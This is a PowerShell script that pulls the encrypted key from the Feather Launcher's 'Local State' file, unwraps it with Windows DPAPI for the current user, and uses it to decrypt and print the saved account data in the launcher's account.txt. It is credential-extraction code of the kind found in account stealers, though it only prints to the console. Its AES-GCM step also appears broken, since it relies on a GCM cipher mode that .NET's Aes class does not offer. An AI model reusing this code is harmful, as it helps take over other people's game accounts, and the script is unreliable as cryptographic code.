Add-Type -AssemblyName System.Security
Add-Type -AssemblyName System.Core

function Base64-Decode {
    param([string]$encoded)
    
    $b64chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    $ret = New-Object System.Collections.ArrayList
    $i = 0
    $inPos = 0
    $char_array_4 = @(0,0,0,0)
    $char_array_3 = @(0,0,0)
    
    $in_len = $encoded.Length
    
    while ($in_len -gt 0 -and $encoded[$inPos] -ne '=' -and 
           ($encoded[$inPos] -match '[a-zA-Z0-9+/]')) {
        $char_array_4[$i] = $encoded[$inPos]
        $i++
        $inPos++
        $in_len--
        
        if ($i -eq 4) {
            for ($j=0; $j -lt 4; $j++) {
                $char_array_4[$j] = $b64chars.IndexOf([char]$char_array_4[$j])
            }
            
            $char_array_3[0] = ($char_array_4[0] -shl 2) -bor (($char_array_4[1] -band 0x30) -shr 4)
            $char_array_3[1] = (($char_array_4[1] -band 0x0f) -shl 4) -bor (($char_array_4[2] -band 0x3c) -shr 2)
            $char_array_3[2] = (($char_array_4[2] -band 0x03) -shl 6) -bor $char_array_4[3]
            
            for ($j=0; $j -lt 3; $j++) {
                [void]$ret.Add([byte]$char_array_3[$j])
            }
            $i = 0
        }
    }
    
    if ($i -gt 0) {
        for ($j=$i; $j -lt 4; $j++) {
            $char_array_4[$j] = 0
        }
        
        for ($j=0; $j -lt 4; $j++) {
            $char_array_4[$j] = $b64chars.IndexOf([char]$char_array_4[$j])
        }
        
        $char_array_3[0] = ($char_array_4[0] -shl 2) -bor (($char_array_4[1] -band 0x30) -shr 4)
        $char_array_3[1] = (($char_array_4[1] -band 0x0f) -shl 4) -bor (($char_array_4[2] -band 0x3c) -shr 2)
        $char_array_3[2] = (($char_array_4[2] -band 0x03) -shl 6) -bor $char_array_4[3]
        
        for ($j=0; $j -lt ($i - 1); $j++) {
            [void]$ret.Add([byte]$char_array_3[$j])
        }
    }
    
    return [byte[]]$ret
}

function Read-BinaryFile {
    param([string]$path)
    return [System.IO.File]::ReadAllBytes($path)
}

function Read-TextFile {
    param([string]$path)
    return [System.IO.File]::ReadAllText($path)
}

function Extract-Base64Key {
    param([string]$content)
    
    $pattern = '"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"'
    $match = [regex]::Match($content, $pattern)
    
    if ($match.Success -and $match.Groups.Count -gt 1) {
        return $match.Groups[1].Value
    }
    return ""
}

function Decrypt-DPAPI {
    param([byte[]]$encryptedData)
    
    try {
        # Remove DPAPI prefix if present
        if ($encryptedData.Length -gt 5 -and 
            $encryptedData[0] -eq 0x44 -and  # D
            $encryptedData[1] -eq 0x50 -and  # P
            $encryptedData[2] -eq 0x41 -and  # A
            $encryptedData[3] -eq 0x50 -and  # P
            $encryptedData[4] -eq 0x49) {    # I
            $encryptedData = $encryptedData[5..($encryptedData.Length-1)]
        }
        
        # Use .NET DPAPI to decrypt
        $scope = [System.Security.Cryptography.DataProtectionScope]::CurrentUser
        $decrypted = [System.Security.Cryptography.ProtectedData]::Unprotect(
            $encryptedData, $null, $scope)
        
        return $decrypted
    }
    catch {
        return $null
    }
}

function Decrypt-AESGCM {
    param([byte[]]$key, [byte[]]$encryptedData)
    
    if ($encryptedData.Length -lt (3 + 12 + 16)) {
        return $null
    }
    
    # Check v10 prefix
    if ($encryptedData[0] -ne 0x76 -or  # v
        $encryptedData[1] -ne 0x31 -or  # 1
        $encryptedData[2] -ne 0x30) {   # 0
        return $null
    }
    
    # Extract components
    $nonce = $encryptedData[3..14]  # 12 bytes
    $ciphertext = $encryptedData[15..($encryptedData.Length-17)]
    $tag = $encryptedData[($encryptedData.Length-16)..($encryptedData.Length-1)]
    
    try {
        # Create AES-GCM using .NET
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.Key = $key
        $aes.Mode = [System.Security.Cryptography.CipherMode]::GCM
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
        
        $decryptor = $aes.CreateDecryptor()
        
        # Combine nonce + ciphertext + tag for decryption
        $combined = $nonce + $ciphertext + $tag
        $decrypted = $decryptor.TransformFinalBlock($combined, 0, $combined.Length)
        
        # Remove nonce and tag from result
        $decrypted = $decrypted[12..($decrypted.Length-17)]
        
        return $decrypted
    }
    catch {
        return $null
    }
}

# Main execution - NOW WITH DYNAMIC PATHS
try {
    # Get current user's profile path dynamically
    $userProfile = $env:USERPROFILE
    
    # Build paths using the actual username
    $localStatePath = Join-Path $userProfile "AppData\Roaming\Feather Launcher\Local State"
    $accountPath = Join-Path $userProfile "AppData\Roaming\.feather\account.txt"
    
    Write-Host "found feather"
    Write-Host "Looking for files in: $userProfile"
    
    # Read Local State file
    $content = Read-TextFile $localStatePath
    $base64Key = Extract-Base64Key $content
    
    if ([string]::IsNullOrEmpty($base64Key)) {
        Write-Host "No encrypted key found"
        exit 1
    }
    
    # Decode base64
    $encryptedBlob = Base64-Decode $base64Key
    
    # Decrypt with DPAPI
    $aesKey = Decrypt-DPAPI $encryptedBlob
    if ($aesKey -eq $null) {
        Write-Host "DPAPI decryption failed"
        exit 1
    }
    
    Write-Host "got aes key"
    
    # Read encrypted account file
    $encryptedAccount = Read-BinaryFile $accountPath
    
    # Decrypt with AES-GCM
    $decryptedData = Decrypt-AESGCM $aesKey $encryptedAccount
    if ($decryptedData -eq $null) {
        Write-Host "AES decryption failed"
        exit 1
    }
    
    # Output results
    Write-Host "decrypted account.txt:"
    $decryptedText = [System.Text.Encoding]::UTF8.GetString($decryptedData)
    Write-Host $decryptedText
    
    exit 0
}
catch {
    Write-Host "Error: $_"
    exit 1
}
